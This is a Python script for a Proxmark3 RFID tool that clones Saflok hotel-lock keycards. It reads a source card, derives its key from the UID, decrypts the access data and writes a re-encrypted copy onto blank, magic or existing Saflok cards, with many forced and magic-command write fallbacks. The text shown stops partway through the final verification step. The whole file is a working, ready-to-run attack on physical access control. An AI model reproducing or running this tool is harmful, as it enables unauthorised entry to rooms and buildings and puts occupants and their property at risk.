#!/usr/bin/env python3
"""
Proxmark3 Saflok Card Cloning Script (Iceman/RRG Edition)

This script uses the Proxmark3 with Iceman/RRG firmware to:
1. Read a source Saflok card and decrypt its data using native Saflok commands
2. Request a new blank card
3. Read the new card's UID
4. Re-encrypt the Saflok data using the new card's UID
5. Write the encrypted data to the new card

Requirements:
- Proxmark3 with Iceman/RRG firmware
- proxmark3 client (pm3) at ~/proxmark3/pm3
- A source Saflok card to clone
- A blank MIFARE Classic 1K card (regular, not magic)

Usage:
    python3 proxmark_clone_saflok.py [path_to_pm3_client] [--debug]
    
Default pm3 client path: ~/proxmark3/pm3
Use --debug flag to see detailed command output for troubleshooting
"""

import subprocess
import sys
import os
import time
import re
from typing import Dict, Optional, Tuple

# Import our Saflok parser functions
from saflok_parser import (
    generate_saflok_key, decrypt_card, encrypt_card, 
    encode_saflok_data, BASIC_ACCESS_BYTE_NUM, saflok_parse
)


class Proxmark3Controller:
    """Controller for Proxmark3 operations with Iceman/RRG firmware."""
    
    def __init__(self, pm3_client=None, debug=False):
        """
        Initialize Proxmark3 controller.
        
        Args:
            pm3_client: Path to proxmark3 client executable (default: ~/proxmark3/pm3)
            debug: Enable debug output for commands
        """
        if pm3_client is None:
            # Default to Iceman/RRG location
            pm3_client = os.path.expanduser("~/proxmark3/pm3")
        else:
            pm3_client = os.path.expanduser(pm3_client)
        
        self.pm3_client = pm3_client
        self.is_iceman = True  # Assume Iceman/RRG firmware
        self.debug = debug
        self.check_proxmark3()
    
    def check_proxmark3(self):
        """Check if Proxmark3 client is available."""
        try:
            result = subprocess.run(
                [self.pm3_client, "--help"],
                capture_output=True,
                timeout=5
            )
            if result.returncode != 0:
                print(f"Warning: Proxmark3 client returned non-zero exit code")
        except FileNotFoundError:
            print(f"ERROR: Proxmark3 client '{self.pm3_client}' not found!")
            print("Please install proxmark3 or provide the correct path.")
            sys.exit(1)
        except subprocess.TimeoutExpired:
            print(f"Warning: Proxmark3 client timed out on help command")
    
    def run_command(self, command: str, timeout=30) -> str:
        """
        Run a Proxmark3 command and return the output.
        
        Args:
            command: Command to run (without 'hf mf' prefix)
            timeout: Command timeout in seconds
            
        Returns:
            Command output as string
        """
        if self.debug:
            print(f"[DEBUG] Running command: {command}")
        
        try:
            # Run command using -c flag for direct command execution
            result = subprocess.run(
                [self.pm3_client, "-c", command],
                capture_output=True,
                text=True,
                timeout=timeout
            )
            output = result.stdout + result.stderr
            
            if self.debug:
                print(f"[DEBUG] Command output: {output[:200]}...")
            
            return output
        except subprocess.TimeoutExpired:
            print(f"ERROR: Command timed out: {command}")
            return ""
        except Exception as e:
            print(f"ERROR running command: {e}")
            return ""
    
    def read_card_uid(self) -> Optional[bytes]:
        """
        Read UID from a MIFARE Classic card.
        
        Returns:
            4-byte UID or None if failed
        """
        print("Reading card UID...")
        output = self.run_command("hf 14a info")
        
        # Parse UID from output
        # Looking for lines like: "UID : 12 34 56 78"
        uid_match = re.search(r'UID\s*:\s*([0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2})', output)
        
        if uid_match:
            uid_str = uid_match.group(1).replace(' ', '')
            uid = bytes.fromhex(uid_str)
            print(f"UID: {' '.join(f'{b:02X}' for b in uid)}")
            return uid
        else:
            print("ERROR: Could not read UID from card")
            return None
    
    def read_block(self, block_num: int, key: bytes, key_type='A') -> Optional[bytes]:
        """
        Read a block from MIFARE Classic card (Iceman/RRG syntax).
        
        Args:
            block_num: Block number to read (0-63)
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            16-byte block data or None if failed
        """
        key_hex = ''.join(f'{b:02X}' for b in key)
        key_flag = "-a" if key_type == 'A' else "-b"
        command = f"hf mf rdbl --blk {block_num} {key_flag} -k {key_hex}"
        output = self.run_command(command)
        
        # Parse block data from Iceman output
        # Looking for lines like: "[=]   1 | 99 C0 99 56 06 69 13 65 60 E3 D7 54 B6 AD 3D D4 | ...V.i.e`..T..=."
        # Format: [=]  <block_num> | <16 hex bytes with spaces> | <ascii>
        block_match = re.search(r'\[\=\]\s+\d+\s+\|\s+([0-9A-Fa-f\s]{47})\s+\|', output)
        
        if block_match:
            block_str = block_match.group(1).replace(' ', '')
            if len(block_str) == 32:  # 16 bytes = 32 hex chars
                return bytes.fromhex(block_str)
        
        return None
    
    def debug_card_state(self, block_num: int, key: bytes) -> None:
        """
        Debug function to show the current state of a card block.
        
        Args:
            block_num: Block to examine
            key: Key to use for reading
        """
        if not self.debug:
            return
        
        print(f"[DEBUG] === Card State Debug for Block {block_num} ===")
        
        # Try to read with both key A and B
        for key_type in ['A', 'B']:
            print(f"[DEBUG] Reading block {block_num} with key {key_type}...")
            data = self.read_block(block_num, key, key_type)
            if data:
                print(f"[DEBUG] Block {block_num} (key {key_type}): {' '.join(f'{b:02X}' for b in data)}")
            else:
                print(f"[DEBUG] Block {block_num} (key {key_type}): READ FAILED")
        
        # Try to read sector trailer
        sector = block_num // 4
        trailer_block = sector * 4 + 3
        if block_num != trailer_block:
            print(f"[DEBUG] Reading sector {sector} trailer (block {trailer_block})...")
            trailer = self.read_block(trailer_block, key, 'A')
            if trailer:
                print(f"[DEBUG] Sector {sector} trailer: {' '.join(f'{b:02X}' for b in trailer)}")
                # Parse trailer
                key_a = trailer[:6]
                access_bits = trailer[6:10]
                key_b = trailer[10:16]
                print(f"[DEBUG] Key A: {' '.join(f'{b:02X}' for b in key_a)}")
                print(f"[DEBUG] Access bits: {' '.join(f'{b:02X}' for b in access_bits)}")
                print(f"[DEBUG] Key B: {' '.join(f'{b:02X}' for b in key_b)}")
            else:
                print(f"[DEBUG] Sector {sector} trailer: READ FAILED")
        
        print(f"[DEBUG] === End Card State Debug ===")

    def detect_card_type(self) -> str:
        """
        Detect the card type to determine if special handling is needed.
        
        Returns:
            Card type string ("FM11RF08S", "FM11RF08S_PROTECTED", "MIFARE_CLASSIC", "MAGIC_CARD", "UNKNOWN")
        """
        output = self.run_command("hf 14a info")
        mf_output = self.run_command("hf mf info")
        
        # Look for specific card type indicators
        if "FM11RF08S" in mf_output or "fm11rf08s" in mf_output.lower():
            # Check if this is a write-protected FM11RF08S
            if self._is_fm11rf08s_protected():
                return "FM11RF08S_PROTECTED"
            return "FM11RF08S"
        elif "MIFARE Classic" in output or "mifare classic" in output.lower():
            # Check if it might be a magic card
            if self._detect_magic_card():
                return "MAGIC_CARD"
            return "MIFARE_CLASSIC"
        elif "1K" in output and ("MIFARE" in output or "mifare" in output.lower()):
            # Check if it might be a magic card
            if self._detect_magic_card():
                return "MAGIC_CARD"
            return "MIFARE_CLASSIC"
        else:
            return "UNKNOWN"
    
    def _is_fm11rf08s_protected(self) -> bool:
        """
        Check if this FM11RF08S has write protection issues.
        
        Returns:
            True if the card appears to have write protection
        """
        if self.debug:
            print(f"[DEBUG] Testing FM11RF08S write protection...")
        
        # First, try to read the sector trailer to see if keys are corrupted
        trailer_output = self.run_command("hf mf rdbl --blk 3 -a -k FFFFFFFFFFFF")
        if "000000000000" in trailer_output:
            if self.debug:
                print(f"[DEBUG] FM11RF08S has corrupted keys in trailer")
        
        # Get the UID to calculate the expected Saflok key
        uid_output = self.run_command("hf 14a info")
        uid_match = re.search(r'UID\s*:\s*([0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2}\s+[0-9A-Fa-f]{2})', uid_output)
        
        if uid_match:
            uid_str = uid_match.group(1).replace(' ', '')
            uid = bytes.fromhex(uid_str)
            
            # Import the key generation function
            try:
                from saflok_parser import generate_saflok_key
                expected_key = generate_saflok_key(uid)
                key_hex = ''.join(f'{b:02X}' for b in expected_key)
                
                if self.debug:
                    print(f"[DEBUG] Testing with calculated Saflok key: {key_hex}")
                
                # Try to read block 1 with the calculated key
                read_output = self.run_command(f"hf mf rdbl --blk 1 -a -k {key_hex}")
                if "error" not in read_output.lower() and "fail" not in read_output.lower():
                    # Can read, now test if we can write
                    test_data = "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF"
                    write_output = self.run_command(f"hf mf wrbl --blk 1 -a -k {key_hex} -d {test_data}")
                    
                    if "fail" in write_output.lower() or "error" in write_output.lower():
                        if self.debug:
                            print(f"[DEBUG] FM11RF08S can read but not write - write protected")
                        return True
                
            except ImportError:
                if self.debug:
                    print(f"[DEBUG] Cannot import saflok_parser for key calculation")
        
        return False
    
    def handle_fm11rf08s_protected(self, block_num: int, data: bytes, key: bytes) -> bool:
        """
        Handle write-protected FM11RF08S cards that can't be written with standard commands.
        
        Args:
            block_num: Block number to write
            data: Data to write
            key: Key (may not work due to protection)
            
        Returns:
            True if successful
        """
        print(f"⚠ FM11RF08S write protection detected for block {block_num}")
        print()
        print("This FM11RF08S card appears to have hardware write protection.")
        print("This is common with some Fudan FM11RF08S variants after recovery.")
        print()
        print("Diagnosis:")
        print("✓ Card can be read successfully")  
        print("✗ Card cannot be written to (hardware protection)")
        print("✗ Magic commands are disabled/blocked")
        print()
        print("Solutions:")
        print("1. ⭐ RECOMMENDED: Use a different card type:")
        print("   • Standard MIFARE Classic 1K (most reliable)")
        print("   • Known-good magic card (Gen1A/Gen1B)")
        print("   • Different FM11RF08S from another batch/manufacturer")
        print()
        print("2. Try using this card as a 'read-only' source card instead")
        print("   (if it contains valid Saflok data)")
        print()
        print("3. Contact the card supplier - some FM11RF08S batches")
        print("   have factory write protection that cannot be bypassed")
        print()
        print("This particular FM11RF08S variant is suitable for reading")
        print("existing Saflok data but cannot be programmed with new data.")
        
        return False
    
    def _detect_magic_card(self) -> bool:
        """
        Try to detect if this is a Chinese magic card that responds to magic commands.
        
        Returns:
            True if card appears to be a magic card
        """
        if self.debug:
            print(f"[DEBUG] Testing for magic card capabilities...")
        
        # Try a harmless magic command to see if the card responds
        magic_test_commands = [
            "hf mf cgetblk --blk 0",  # Try to read block 0 with magic command
            "hf mf cgetsc --sc 0",    # Try to read sector 0 with magic command
        ]
        
        for cmd in magic_test_commands:
            output = self.run_command(cmd)
            if "success" in output.lower() or "ok" in output.lower() or len(output.split()) > 10:
                if self.debug:
                    print(f"[DEBUG] Magic card detected - responds to: {cmd}")
                return True
        
        if self.debug:
            print(f"[DEBUG] No magic card response detected")
        return False

    def write_block(self, block_num: int, data: bytes, key: bytes, key_type='A') -> bool:
        """
        Write a block to MIFARE Classic card with FM11RF08S support.
        
        Args:
            block_num: Block number to write (0-63)
            data: 16-byte data to write
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            True if successful
        """
        if len(data) != 16:
            print(f"ERROR: Block data must be 16 bytes, got {len(data)}")
            return False
        
        key_hex = ''.join(f'{b:02X}' for b in key)
        data_hex = ''.join(f'{b:02X}' for b in data)
        key_flag = "-a" if key_type == 'A' else "-b"
        
        # Detect card type for special handling
        card_type = self.detect_card_type()
        
        if self.debug:
            print(f"[DEBUG] Writing block {block_num} with card type: {card_type}")
            self.debug_card_state(block_num, key)
        
        # Handle write-protected FM11RF08S cards
        if card_type == "FM11RF08S_PROTECTED":
            return self.handle_fm11rf08s_protected(block_num, data, key)
        
        # Try multiple write methods for compatibility
        success = False
        
        # Method 1: Standard write with force flag for sector trailers
        force_flag = " --force" if block_num % 4 == 3 else ""
        command = f"hf mf wrbl --blk {block_num} {key_flag} -k {key_hex} -d {data_hex}{force_flag}"
        output = self.run_command(command)
        
        if self._check_write_success(output, block_num, data, key, key_type):
            return True
        
        # Method 2: Try magic card commands if standard write fails (for any card type)
        if not success and ("fail" in output.lower() or "error" in output.lower() or card_type in ["FM11RF08S", "MAGIC_CARD"]):
            print(f"Standard write failed for block {block_num}, trying magic card commands...")
            
            # Try different magic command variations
            magic_commands = [
                f"hf mf csetblk --blk {block_num} -d {data_hex}",
                f"hf mf csetblk {block_num} {data_hex}",  # Alternative syntax
            ]
            
            # For magic cards, also try without any authentication
            if card_type == "MAGIC_CARD":
                magic_commands.extend([
                    f"hf mf csetblk --blk {block_num} --force -d {data_hex}",
                    f"hf mf cwrbl --blk {block_num} -d {data_hex}",  # Alternative magic write
                ])
            
            for cmd in magic_commands:
                if self.debug:
                    print(f"[DEBUG] Trying magic command: {cmd}")
                magic_output = self.run_command(cmd)
                
                if self._check_write_success(magic_output, block_num, data, key, key_type):
                    print(f"✓ Magic card write successful for block {block_num}")
                    return True
            
            # Method 3: Try with different magic card types (Gen1A, Gen1B, Gen2)
            print(f"Standard magic commands failed, trying alternative magic methods...")
            
            # Try Chinese magic card commands
            chinese_magic_commands = [
                f"hf mf csetuid {data_hex[:8]}",  # If block 0, try UID set
                f"hf mf cwipe",  # Wipe and reinitialize
            ]
            
            for cmd in chinese_magic_commands:
                if block_num == 0 and "csetuid" in cmd:  # Only for block 0
                    magic_output = self.run_command(cmd)
                    if "success" in magic_output.lower() or "ok" in magic_output.lower():
                        print(f"✓ UID magic command successful")
                        # After UID change, try writing the block again
                        time.sleep(0.2)
                        retry_output = self.run_command(f"hf mf wrbl --blk {block_num} {key_flag} -k {key_hex} -d {data_hex}")
                        if self._check_write_success(retry_output, block_num, data, key, key_type):
                            return True
                
                elif "cwipe" in cmd and block_num in [1, 2]:  # For data blocks, try wipe first
                    magic_output = self.run_command(cmd)
                    if "success" in magic_output.lower() or "ok" in magic_output.lower():
                        print(f"✓ Card wipe successful, retrying write...")
                        time.sleep(0.2)
                        # Reinitialize keys
                        trailer_data = key + bytes.fromhex('78778800') + key
                        trailer_cmd = f"hf mf csetblk --blk 3 -d {trailer_data.hex().upper()}"
                        self.run_command(trailer_cmd)
                        time.sleep(0.1)
                        # Try write again
                        retry_output = self.run_command(f"hf mf wrbl --blk {block_num} {key_flag} -k {key_hex} -d {data_hex}")
                        if self._check_write_success(retry_output, block_num, data, key, key_type):
                            return True
            
            # Method 4: Try with explicit authentication timing
            print(f"Magic write failed, trying with explicit authentication...")
            auth_command = f"hf mf auth --blk {block_num} {key_flag} -k {key_hex}"
            auth_output = self.run_command(auth_command)
            
            if "success" in auth_output.lower() or "auth ok" in auth_output.lower() or "authenticated" in auth_output.lower():
                # Now try the write again
                time.sleep(0.1)  # Small delay for timing
                command = f"hf mf wrbl --blk {block_num} {key_flag} -k {key_hex} -d {data_hex}{force_flag}"
                output = self.run_command(command)
                
                if self._check_write_success(output, block_num, data, key, key_type):
                    print(f"✓ Write with explicit auth successful for block {block_num}")
                    return True
            
            # Method 5: Try treating as different magic card variants
            print(f"Trying alternative magic card approaches...")
            
            # Try direct memory access commands
            alt_commands = [
                f"hf mf wrbl --blk {block_num} -d {data_hex} --force",  # Force without key
                f"hf 14a raw -c {data_hex}",  # Raw command
            ]
            
            for alt_cmd in alt_commands:
                if self.debug:
                    print(f"[DEBUG] Trying alternative: {alt_cmd}")
                alt_output = self.run_command(alt_cmd)
                
                if self._check_write_success(alt_output, block_num, data, key, key_type):
                    print(f"✓ Alternative write method successful for block {block_num}")
                    return True
        
        print(f"✗ All write methods failed for block {block_num}")
        if self.debug:
            print(f"[DEBUG] Final attempt - checking if block was written anyway...")
            final_check = self.read_block(block_num, key, key_type)
            if final_check == data:
                print(f"✓ Surprise! Block {block_num} was actually written successfully")
                return True
            elif final_check:
                print(f"[DEBUG] Block contains: {' '.join(f'{b:02X}' for b in final_check)}")
        
        return False
    
    def _check_write_success(self, output: str, block_num: int, data: bytes, key: bytes, key_type: str) -> bool:
        """
        Check if a write operation was successful.
        
        Args:
            output: Command output to check
            block_num: Block number that was written
            data: Data that should have been written
            key: Key used for verification
            key_type: Key type for verification
            
        Returns:
            True if write was successful
        """
        # Check for explicit success indicators
        success_indicators = ["success", "write ok", "ok", "done", "written", "complete"]
        failure_indicators = ["error", "fail", "timeout", "can't select card", "auth failed", "write failed", "no tag"]
        
        output_lower = output.lower()
        
        if self.debug:
            print(f"[DEBUG] Checking write success for block {block_num}")
            print(f"[DEBUG] Output keywords: {[word for word in output_lower.split() if any(ind in word for ind in success_indicators + failure_indicators)]}")
        
        # Check for explicit success
        if any(indicator in output_lower for indicator in success_indicators):
            if self.debug:
                print(f"[DEBUG] Found success indicator in output")
            return True
        
        # Check for explicit failure
        if any(indicator in output_lower for indicator in failure_indicators):
            if self.debug:
                print(f"[DEBUG] Found failure indicator in output")
            return False
        
        # If unclear, verify by reading back (with small delay)
        if self.debug:
            print(f"[DEBUG] No clear success/failure indicator, verifying by readback")
        
        time.sleep(0.1)  # Longer delay for verification
        read_data = self.read_block(block_num, key, key_type)
        success = read_data == data
        
        if success:
            print(f"✓ Write verified by readback for block {block_num}")
        else:
            print(f"✗ Write verification failed for block {block_num}")
            if self.debug and read_data:
                print(f"[DEBUG] Expected: {' '.join(f'{b:02X}' for b in data)}")
                print(f"[DEBUG] Got:      {' '.join(f'{b:02X}' for b in read_data)}")
        
        return success
    
    def write_sector_trailer_fm11rf08s(self, sector: int, key_a: bytes, access_bits: bytes, key_b: bytes) -> bool:
        """
        Write sector trailer with FM11RF08S specific handling.
        
        Args:
            sector: Sector number (0-15)
            key_a: 6-byte key A
            access_bits: 4-byte access bits
            key_b: 6-byte key B
            
        Returns:
            True if successful
        """
        block_num = sector * 4 + 3  # Sector trailer block
        trailer_data = key_a + access_bits + key_b
        
        print(f"Writing sector {sector} trailer (block {block_num}) with FM11RF08S handling...")
        
        # For FM11RF08S, we might need to use magic commands for sector trailers
        card_type = self.detect_card_type()
        
        if card_type == "FM11RF08S":
            # Try magic card method first for FM11RF08S
            data_hex = ''.join(f'{b:02X}' for b in trailer_data)
            magic_command = f"hf mf csetblk --blk {block_num} -d {data_hex}"
            output = self.run_command(magic_command)
            
            if self._check_write_success(output, block_num, trailer_data, key_a, 'A'):
                print(f"✓ FM11RF08S magic write successful for sector {sector} trailer")
                return True
            
            # If magic failed, try with default key first
            default_key = bytes.fromhex('FFFFFFFFFFFF')
            if self.write_block(block_num, trailer_data, default_key, 'A'):
                print(f"✓ FM11RF08S trailer write with default key successful")
                return True
        
        # Fallback to standard method
        return self.write_block(block_num, trailer_data, key_a, 'A')
    
    def initialize_fm11rf08s_card(self, target_key: bytes) -> bool:
        """
        Initialize FM11RF08S card for Saflok use.
        
        Args:
            target_key: The Saflok key to set for the card
            
        Returns:
            True if successful
        """
        print("Initializing FM11RF08S card for Saflok...")
        
        # FM11RF08S cards sometimes need to be "wiped" first
        wipe_command = "hf mf cwipe"
        wipe_output = self.run_command(wipe_command)
        
        if "success" in wipe_output.lower() or "ok" in wipe_output.lower():
            print("✓ Card wiped successfully")
            time.sleep(0.2)  # Give card time to reset
        else:
            print("⚠ Card wipe failed or not supported, continuing...")
        
        # Set up sector 0 with Saflok keys and access bits
        # Access bits: 78 77 88 00 (standard Saflok configuration)
        access_bits = bytes.fromhex('78778800')
        
        if self.write_sector_trailer_fm11rf08s(0, target_key, access_bits, target_key):
            print("✓ Sector 0 trailer initialized for FM11RF08S")
            return True
        else:
            print("✗ Failed to initialize sector 0 trailer")
            return False
    
    def erase_block(self, block_num: int, key: bytes, key_type='A') -> bool:
        """
        Erase a block (write zeros).
        
        Args:
            block_num: Block number to erase
            key: 6-byte key
            key_type: 'A' or 'B'
            
        Returns:
            True if successful
        """
        zero_data = bytes(16)
        return self.write_block(block_num, zero_data, key, key_type)
    
    def saflok_dump(self) -> Optional[str]:
        """
        Use Iceman's native Saflok dump command.
        
        Returns:
            Raw output from the dump command or None if failed
        """
        if self.is_iceman:
            print("Using Iceman/RRG native Saflok dump command...")
            command = "hf mf saflok dump"
            output = self.run_command(command)
            return output
        return None
    
    def saflok_clone(self) -> Optional[str]:
        """
        Use Iceman's native Saflok clone command.
        
        Returns:
            Raw output from the clone command or None if failed
        """
        if self.is_iceman:
            print("Using Iceman/RRG native Saflok clone command...")
            command = "hf mf saflok clone"
            output = self.run_command(command)
            return output
        return None


def read_saflok_card(pm3: Proxmark3Controller) -> Tuple[Optional[bytes], Optional[bytes]]:
    """
    Read and decrypt a Saflok card.
    
    Args:
        pm3: Proxmark3 controller
        
    Returns:
        Tuple of (UID, decrypted_bytes) or (None, None) if failed
    """
    print("\n" + "=" * 70)
    print("STEP 1: Reading source Saflok card")
    print("=" * 70)
    print("Please place the SOURCE Saflok card on the Proxmark3 antenna...")
    input("Press Enter when ready...")
    
    # Read UID with retries
    uid = None
    attempt = 0
    
    while not uid:
        attempt += 1
        print(f"\nAttempt {attempt}: Reading source card UID...")
        uid = pm3.read_card_uid()
        
        if uid:
            print(f"✓ UID: {' '.join(f'{b:02X}' for b in uid)}")
            break
        
        print("⚠ Could not read card UID")
        print("\nTips for better card positioning:")
        print("  • Place card flat on the antenna")
        print("  • Center the card over the antenna coil")
        print("  • Try rotating the card 90 degrees")
        print("  • Move card slightly up/down or left/right")
        
        retry = input(f"\nTry again? (yes/no) [yes]: ").strip().lower()
        if retry and retry not in ['yes', 'y', '']:
            print("Aborting...")
            return None, None
    
    if not uid:
        return None, None
    
    # Generate key from UID
    key = generate_saflok_key(uid)
    print(f"✓ Generated key: {' '.join(f'{b:02X}' for b in key)}")
    
    # Read blocks 1 and 2 (contain Saflok data) with retries
    print("\nReading card data blocks...")
    block1 = None
    block2 = None
    attempt = 0
    
    while not (block1 and block2):
        attempt += 1
        if attempt > 1:
            print(f"\nAttempt {attempt}: Retrying block read...")
            retry = input("Press Enter to retry (or 'no' to abort): ").strip().lower()
            if retry == 'no':
                print("\n✗ Aborting card read")
                return None, None
        
        block1 = pm3.read_block(1, key, 'A')
        block2 = pm3.read_block(2, key, 'A')
        
        if block1 and block2:
            break
        
        print("⚠ Failed to read blocks. Please adjust card position.")
    
    print(f"✓ Block 1: {' '.join(f'{b:02X}' for b in block1)}")
    print(f"✓ Block 2: {' '.join(f'{b:02X}' for b in block2)}")
    
    # Extract and decrypt basic access data
    basic_access = bytearray(BASIC_ACCESS_BYTE_NUM)
    basic_access[:16] = block1
    basic_access[16] = block2[0]
    
    print(f"\nEncrypted data: {' '.join(f'{b:02X}' for b in basic_access)}")
    
    decrypted = decrypt_card(basic_access, BASIC_ACCESS_BYTE_NUM)
    print(f"Decrypted data:  {' '.join(f'{b:02X}' for b in decrypted)}")
    
    # Parse the decrypted data
    blocks = {1: block1, 2: block2}
    parsed_output = saflok_parse(uid, blocks)
    
    if parsed_output:
        print("\n" + "=" * 70)
        print("Source Card Information:")
        print("=" * 70)
        print(parsed_output)
    
    # Return UID and decrypted data
    return uid, decrypted


def clone_to_new_card(pm3: Proxmark3Controller, source_decrypted: bytes) -> bool:
    """
    Clone Saflok data to a new card (works with blank or existing Saflok cards).
    
    Args:
        pm3: Proxmark3 controller
        source_decrypted: Decrypted data from source card
        
    Returns:
        True if successful
    """
    print("\n" + "=" * 70)
    print("STEP 2: Preparing target card")
    print("=" * 70)
    print("Please REMOVE the source card and place the TARGET card")
    print("(blank or existing Saflok card) on the Proxmark3 antenna...")
    input("Press Enter when ready...")
    
    # Try to read new card UID with retries
    new_uid = None
    attempt = 0
    
    while not new_uid:
        attempt += 1
        print(f"\nAttempt {attempt}: Reading target card UID...")
        new_uid = pm3.read_card_uid()
        
        if new_uid:
            break
        
        print("⚠ Could not read card UID")
        print("\nTips for better card positioning:")
        print("  • Place card flat on the antenna")
        print("  • Center the card over the antenna coil")
        print("  • Try rotating the card 90 degrees")
        print("  • Move card slightly up/down or left/right")
        print("  • Make sure there's no metal nearby")
        print("  • Card should be within 1-2cm of the antenna")
        
        retry = input(f"\nTry again? (yes/no) [yes]: ").strip().lower()
        if retry and retry not in ['yes', 'y', '']:
            print("Aborting clone operation")
            return False
    
    print(f"\n✓ Target card UID: {' '.join(f'{b:02X}' for b in new_uid)}")
    
    # Detect card type
    card_type = pm3.detect_card_type()
    print(f"✓ Detected card type: {card_type}")
    
    # Generate key for new card
    new_key = generate_saflok_key(new_uid)
    print(f"✓ Target card key: {' '.join(f'{b:02X}' for b in new_key)}")
    
    # Try to determine which key to use (new key, or default key for blank cards)
    # We'll try the new key first (in case it's already a Saflok card),
    # then fall back to default key
    default_key = bytes.fromhex('FFFFFFFFFFFF')
    
    print("\n" + "=" * 70)
    print("STEP 3: Detecting card type and writing keys")
    print("=" * 70)
    
    # For FM11RF08S cards, we may need special initialization
    if card_type == "FM11RF08S":
        print("FM11RF08S detected - using specialized initialization...")
        
        # First try to read with default key (blank card)
        test_block = pm3.read_block(1, default_key, 'A')
        
        if test_block:
            print("✓ Card appears to be blank, initializing for Saflok...")
            if not pm3.initialize_fm11rf08s_card(new_key):
                print("✗ Failed to initialize FM11RF08S card")
                return False
            current_key = new_key
        else:
            # Try with Saflok key (already programmed card)
            test_block = pm3.read_block(1, new_key, 'A')
            if test_block:
                print("✓ Card already programmed with Saflok key")
                current_key = new_key
            else:
                print("⚠ Cannot authenticate with FM11RF08S card, trying forced initialization...")
                if not pm3.initialize_fm11rf08s_card(new_key):
                    print("✗ Failed to initialize FM11RF08S card")
                    return False
                current_key = new_key
    else:
        # Standard MIFARE Classic handling
        # Try to read block 1 with new key (if it's already a Saflok card)
        print("Testing if card is already a Saflok card...")
        test_block = pm3.read_block(1, new_key, 'A')
        
        current_key = new_key if test_block else None
        
        # If that didn't work, try default key (blank card)
        if not current_key:
            print("Testing with default key (blank card)...")
            test_block = pm3.read_block(1, default_key, 'A')
            current_key = default_key if test_block else None
        
        if not current_key:
            print("\n⚠ Cannot authenticate with card using either Saflok key or default key")
            print("\nThe card may need repositioning. Trying again...")
            
            attempt = 0
            while not current_key:
                attempt += 1
                print(f"\nAttempt {attempt}: Please adjust card position...")
                retry = input("Press Enter to retry (or 'no' to abort): ").strip().lower()
                if retry == 'no':
                    print("\n✗ Aborting - cannot authenticate with card")
                    return False
                
                # Try both keys again
                test_block = pm3.read_block(1, new_key, 'A')
                if test_block:
                    current_key = new_key
                    print("✓ Authentication successful with Saflok key!")
                    break
                
                test_block = pm3.read_block(1, default_key, 'A')
                if test_block:
                    current_key = default_key
                    print("✓ Authentication successful with default key!")
                    break
                
                print("⚠ Still cannot authenticate. Try repositioning the card.")
            
            if not current_key:
                return False
        
        if current_key == new_key:
            print("✓ Card is already a Saflok card - will overwrite data")
        else:
            print("✓ Card is blank - will initialize as Saflok card")
        
        # Write sector trailer for sector 0 (block 3) if needed
        # Format: KeyA (6 bytes) | Access Bits (4 bytes) | KeyB (6 bytes)
        # Saflok uses the same key for both A and B
        # Access bits: 78 77 88 (standard Saflok configuration)
        sector0_trailer = new_key + bytes.fromhex('78778800') + new_key
        
        if current_key != new_key:
            print("\nWriting sector 0 trailer (block 3)...")
            if not pm3.write_block(3, sector0_trailer, current_key, 'A'):
                print("ERROR: Failed to write sector 0 trailer")
                return False
            print("✓ Sector 0 trailer written")
            # Update current_key since we just changed it
            current_key = new_key
        else:
            print("\nSector 0 already has correct Saflok keys")
    
    # Re-encrypt the data with the new card's key
    print("\n" + "=" * 70)
    print("STEP 4: Re-encrypting data for target card")
    print("=" * 70)
    
    print(f"Source decrypted: {' '.join(f'{b:02X}' for b in source_decrypted)}")
    
    encrypted_for_new = encrypt_card(source_decrypted, BASIC_ACCESS_BYTE_NUM)
    
    if not encrypted_for_new:
        print("ERROR: Failed to encrypt data for new card")
        return False
    
    print(f"New encrypted:    {' '.join(f'{b:02X}' for b in encrypted_for_new)}")
    
    # Split encrypted data into blocks
    new_block1 = encrypted_for_new[:16]
    new_block2_byte0 = encrypted_for_new[16]
    # Block 2 should have the rest as zeros (or preserve other data)
    new_block2 = bytes([new_block2_byte0]) + bytes(15)
    
    print("\n" + "=" * 70)
    print("STEP 5: Writing encrypted data to target card")
    print("=" * 70)
    
    # For FM11RF08S, add extra retry logic
    max_retries = 3 if card_type == "FM11RF08S" else 1
    
    # Write block 1 (use current_key which is now the new_key)
    print("Writing block 1...")
    success = False
    for attempt in range(max_retries):
        if attempt > 0:
            print(f"Retry {attempt + 1}/{max_retries} for block 1...")
            time.sleep(0.1)  # Small delay between retries for FM11RF08S
        
        if pm3.write_block(1, new_block1, new_key, 'A'):
            success = True
            # For FM11RF08S, add immediate verification
            if card_type == "FM11RF08S":
                time.sleep(0.05)  # Short delay for card to settle
                verify_read = pm3.read_block(1, new_key, 'A')
                if verify_read != new_block1:
                    print(f"⚠ Block 1 verification failed on attempt {attempt + 1}")
                    success = False
                    continue
            break
    
    if not success:
        print("ERROR: Failed to write block 1 after all retries")
        return False
    print("✓ Block 1 written")
    
    # Write block 2
    print("Writing block 2...")
    success = False
    for attempt in range(max_retries):
        if attempt > 0:
            print(f"Retry {attempt + 1}/{max_retries} for block 2...")
            time.sleep(0.1)  # Small delay between retries for FM11RF08S
        
        if pm3.write_block(2, new_block2, new_key, 'A'):
            success = True
            # For FM11RF08S, add immediate verification
            if card_type == "FM11RF08S":
                time.sleep(0.05)  # Short delay for card to settle
                verify_read = pm3.read_block(2, new_key, 'A')
                if verify_read != new_block2:
                    print(f"⚠ Block 2 verification failed on attempt {attempt + 1}")
                    success = False
                    continue
            break
    
    if not success:
        print("ERROR: Failed to write block 2 after all retries")
        return False
    print("✓ Block 2 written")
    
    print("\n" + "=" * 70)
    print("STEP 6: Verifying cloned card")
    print("=" * 70)
    
    # Verify by reading back and decrypting
    verify_block1 = pm3.read_block(1, new_key, 'A')
    verify_block2 = pm3.read_block(2, new_key, 'A')
    
    if not verify_block1 or not verify_block2:
        print("ERROR: Failed to verify written data")
        return False
    
    # Decrypt and compare
    verify_basic_access = bytearray(BASIC_ACCESS_BYTE_NUM)
    verify_basic_access[:16] = verify_block1
    verify_basic_access[16] = verify_block2[0]
    
    verify_decrypted = decrypt_card(verify_basic_access, BASIC_ACCESS_BYTE_NUM)
    
    print(f"Original decrypted: {' '.join(f'{b:02X}' for b in source_decrypted)}")
    print(f"Cloned decrypted:   {' '.join(f'{b:02X}' for b in verify_decrypted)}")
    
    if verify_decrypted == source_decrypted:
